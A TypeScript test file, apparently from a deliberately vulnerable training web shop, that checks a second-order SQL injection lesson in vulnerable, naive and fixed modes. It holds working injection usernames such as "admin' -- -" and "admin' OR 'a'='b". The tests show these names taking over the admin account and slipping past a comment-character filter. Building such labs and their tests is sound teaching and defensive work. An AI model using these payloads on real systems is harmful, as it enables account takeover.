import { after, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, cookiePair, demoFences, getPage, inAttacker, postForm, readTrace, shopSql } from "./helpers.ts";

const base = (mode: string) => `${ORIGINS.shop}/v/sqli-second-order/${mode}`;
const HOSTILE = "admin' -- -";
const NEW_PASSWORD = "taken-over-2026";

const RESTORE =
  "DELETE FROM users WHERE username NOT IN ('admin','erik.lund','anna.berg','sofia.nyman','lars.holm','maja.ek','nils.strand','ida.sund'); UPDATE users SET password_hash = MD5('nordvik-admin-demo-only') WHERE username = 'admin'";
beforeEach(() => shopSql(RESTORE));
after(() => shopSql(RESTORE));

const register = (mode: string, customer: string) => postForm(`${base(mode)}/register`, { customer, address: "mallory@example.com", secret: "x" });
const changePassword = (mode: string, cookie: string, secret: string) => postForm(`${base(mode)}/account/password`, { secret }, cookie);
const signIn = (mode: string, customer: string, secret: string) => postForm(`${base(mode)}/login`, { customer, secret });

/** Registers `name`, changes the password to NEW_PASSWORD and returns the change's response. */
async function registerAndChange(mode: string, name: string) {
  const reg = await register(mode, name);
  assert.equal(reg.status, 303, reg.text);
  assert.equal(reg.location, "account");
  const cookie = cookiePair(reg);
  assert.match(cookie, /^nordvik_session=[0-9a-f]{64}$/);
  return { cookie, changed: await changePassword(mode, cookie, NEW_PASSWORD) };
}

test("vulnerable: a stored username rewrites the admin's password, and the admin back office opens", async () => {
  const { changed } = await registerAndChange("vulnerable", HOSTILE);
  assert.equal(changed.status, 303);
  assert.equal(changed.location, `${new URL(base("vulnerable")).pathname}/account?changed=1`);
  // The change renews the session (CR5): the account page opens with the new cookie.
  const account = await getPage(`${base("vulnerable")}/account?changed=1`, cookiePair(changed));
  assert.match(account.text, /Your password has been changed\./);
  const r = await signIn("vulnerable", "admin", NEW_PASSWORD);
  assert.equal(r.status, 303, r.text);
  assert.equal(r.location, "admin");
  const office = await getPage(`${base("vulnerable")}/admin`, cookiePair(r));
  assert.match(office.text, /Welcome back, admin/);
  // The old admin password no longer works.
  assert.match((await signIn("vulnerable", "admin", "nordvik-admin-demo-only")).text, /Invalid username or password\./);
});

test("vulnerable: sign-up is safe, a duplicate is refused, and the password page needs a session", async () => {
  assert.equal((await register("vulnerable", HOSTILE)).status, 303);
  const again = await register("vulnerable", HOSTILE);
  assert.equal(again.status, 200);
  assert.match(again.text, /That username is taken\./);
  assert.match((await register("vulnerable", "admin")).text, /That username is taken\./);
  assert.equal(await shopSql("SELECT COUNT(*) FROM users WHERE username = 'admin'"), "1\n");
  const anon = await getPage(`${base("vulnerable")}/account/password`);
  assert.equal(anon.status, 303);
  assert.match(anon.location, /(^|\/)login$/);
  const form = await (await fetch(`${base("vulnerable")}/register`)).text();
  const inputs = [...form.matchAll(/<input [^>]*>/g)].map((m) => m[0]);
  assert.deepEqual(inputs.map((i) => /name="(\w+)"/.exec(i)?.[1]), ["customer", "address", "secret"]);
  for (const input of inputs) {
    for (const attr of ['autocomplete="off"', "data-1p-ignore", "data-bwignore", 'data-lpignore="true"', 'data-form-type="other"', 'spellcheck="false"']) {
      assert.ok(input.includes(attr), `${input} has ${attr}`);
    }
  }
  assert.match(form, /<a href="\/v\/sqli-second-order\/vulnerable\/account\/password">Change password<\/a>/);
});

test("vulnerable: the trace shows the UPDATE with the stored name inside", async () => {
  const { changed } = await registerAndChange("vulnerable", "trace-marker-8' -- -");
  assert.equal(changed.status, 303);
  const event = await readTrace("sqli-second-order", (e) => e["kind"] === "sql" && String(e["detail"]).includes("UPDATE") && String(e["detail"]).includes("trace-marker-8"));
  assert.ok(String(event["detail"]).includes("WHERE username = 'trace-marker-8' -- -'"), JSON.stringify(event));
});

test("naive: comment characters are refused at sign-up, but a quote-and-OR name gets through", async () => {
  for (const name of [HOSTILE, "admin' #", "admin'/*"]) {
    const r = await register("naive", name);
    assert.equal(r.status, 200, name);
    assert.match(r.text, /Usernames can&#39;t contain --, # or \/\*\.|Usernames can't contain --, # or \/\*\./);
    assert.equal(r.setCookies.length, 0);
  }
  const { changed } = await registerAndChange("naive", "admin' OR 'a'='b");
  assert.equal(changed.location, `${new URL(base("naive")).pathname}/account?changed=1`);
  const r = await signIn("naive", "admin", NEW_PASSWORD);
  assert.equal(r.status, 303);
  assert.equal(r.location, "admin");
  assert.match((await getPage(`${base("naive")}/admin`, cookiePair(r))).text, /Welcome back, admin/);
});

test("fixed: the hostile name is stored, and only its own password changes", async () => {
  const { changed } = await registerAndChange("fixed", HOSTILE);
  assert.equal(changed.location, `${new URL(base("fixed")).pathname}/account?changed=1`);
  assert.match((await signIn("fixed", "admin", NEW_PASSWORD)).text, /Invalid username or password\./);
  const own = await signIn("fixed", HOSTILE, NEW_PASSWORD);
  assert.equal(own.status, 303);
  assert.equal(own.location, "account");
  assert.match((await getPage(`${base("fixed")}/account`, cookiePair(own))).text, /Welcome back, admin&#39; -- -|Welcome back, admin' -- -/);
  const old = await signIn("fixed", "admin", "nordvik-admin-demo-only");
  assert.equal(old.location, "admin");
});

test("fixed: changing the password ends the user's other sessions and renews this one (CR5)", async () => {
  const reg = await register("fixed", "erik.second");
  const first = cookiePair(reg);
  const other = await signIn("fixed", "erik.second", "x");
  assert.equal(other.status, 303, other.text);
  const second = cookiePair(other);
  assert.equal((await getPage(`${base("fixed")}/account`, second)).status, 200);
  const changed = await changePassword("fixed", first, NEW_PASSWORD);
  assert.equal(changed.status, 303);
  const renewed = cookiePair(changed);
  assert.match(renewed, /^nordvik_session=[0-9a-f]{64}$/, "the change hands this browser a new session");
  assert.notEqual(renewed, first);
  for (const old of [first, second]) {
    const r = await getPage(`${base("fixed")}/account`, old);
    assert.equal(r.status, 303, "an old session is gone");
  }
  const page = await getPage(`${base("fixed")}/account?changed=1`, renewed);
  assert.equal(page.status, 200);
  assert.match(page.text, /Your password has been changed\./);
});

test("the lesson's commands take over the admin", async () => {
  const fences = await demoFences("A03/sql-injection/second-order.md");
  assert.equal(fences.length, 4);
  for (const f of fences) assert.ok(!f.includes("\n"), `one line: ${f}`);
  assert.match(fences[0]!, /-c ~\/shop\.jar/);
  assert.match(fences[1]!, /-b ~\/shop\.jar/);
  assert.match(fences[2]!, /-c ~\/shop\.jar/);
  // The state the lesson creates before step 2: step 1 has registered `admin' -- -` and set the
  // admin's password to taken-over-2026 in the browser.
  const step1 = await registerAndChange("vulnerable", HOSTILE);
  assert.equal(step1.changed.status, 303);
  assert.equal((await signIn("vulnerable", "admin", NEW_PASSWORD)).location, "admin");
  // Step 2's own name and password: the first command prints 303 (a new account, signed in), not a
  // 200 "That username is taken"; the admin then signs in with the terminal's own password.
  const r = await inAttacker(fences, 60_000);
  assert.equal(r.code, 0, r.stderr);
  const lines = r.stdout.trim().split("\n");
  assert.equal(lines[0], "303", `registers a new account: ${r.stdout}`);
  assert.equal(lines[1], "303", `the password change goes through: ${r.stdout}`);
  assert.match(lines[2] ?? "", /^303 -> http:\/\/shop:3000\/v\/sqli-second-order\/vulnerable\/admin$/);
  assert.equal(lines[3], "Welcome back, admin");
  assert.equal((await shopSql("SELECT COUNT(*) FROM users WHERE username = 'admin'' -- -2'")).trim(), "1");
  assert.match((await signIn("vulnerable", "admin", NEW_PASSWORD)).text, /Invalid username or password\./, "step 2 really changed the admin's password");
});
